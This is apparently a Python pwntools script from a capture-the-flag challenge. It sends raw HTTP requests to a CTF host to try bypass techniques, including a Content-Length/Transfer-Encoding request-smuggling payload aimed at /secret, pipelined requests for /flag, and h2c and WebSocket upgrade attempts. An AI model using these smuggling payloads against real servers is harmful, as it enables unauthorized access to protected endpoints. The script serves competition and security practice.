#!/usr/bin/env python3
from pwn import *

context.log_level = 'error'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def full_request(data):
    io = remote(HOST, PORT, level='error')
    io.send(data)
    response = io.recvall(timeout=2)
    io.close()
    return response

# Get full response to check all headers
print("Full response from GET /:")
resp = full_request(b"GET / HTTP/1.1\r\nHost: test\r\n\r\n")
print(resp.decode('latin-1'))

print("\n" + "="*60)
print("Full response from GET /tiny:")
resp = full_request(b"GET /tiny HTTP/1.1\r\nHost: test\r\n\r\n")
print(resp.decode('latin-1'))

# Try request smuggling techniques
print("\n" + "="*60)
print("Content-Length vs Transfer-Encoding conflict:")
smuggle = b"POST / HTTP/1.1\r\n"
smuggle += b"Host: test\r\n"
smuggle += b"Content-Length: 6\r\n"
smuggle += b"Transfer-Encoding: chunked\r\n"
smuggle += b"\r\n"
smuggle += b"0\r\n\r\n"
smuggle += b"GET /secret HTTP/1.1\r\nHost: test\r\n\r\n"
resp = full_request(smuggle)
print(resp[:200].decode('latin-1', errors='ignore'))

# Try Connection header tricks
print("\n" + "="*60)
print("Connection: close with pipelined request:")
pipeline = b"GET / HTTP/1.1\r\nHost: test\r\nConnection: close\r\n\r\n"
pipeline += b"GET /flag HTTP/1.1\r\nHost: test\r\n\r\n"
resp = full_request(pipeline)
print(f"Response length: {len(resp)}")
print(resp.decode('latin-1', errors='ignore'))

# Try Expect: 100-continue
print("\n" + "="*60)
print("Expect: 100-continue:")
expect = b"POST / HTTP/1.1\r\nHost: test\r\nExpect: 100-continue\r\nContent-Length: 10\r\n\r\n"
io = remote(HOST, PORT, level='error')
io.send(expect)
resp = io.recvall(timeout=2)
print(resp.decode('latin-1', errors='ignore'))
io.close()

# Try HTTP/2 upgrade
print("\n" + "="*60)
print("HTTP/2 upgrade attempt:")
h2 = b"GET / HTTP/1.1\r\nHost: test\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQAoAAAAAIAAAAA\r\n\r\n"
resp = full_request(h2)
print(resp.decode('latin-1', errors='ignore'))

# Try WebSocket upgrade
print("\n" + "="*60)
print("WebSocket upgrade:")
ws = b"GET / HTTP/1.1\r\nHost: test\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
ws += b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n"
resp = full_request(ws)
print(resp.decode('latin-1', errors='ignore'))
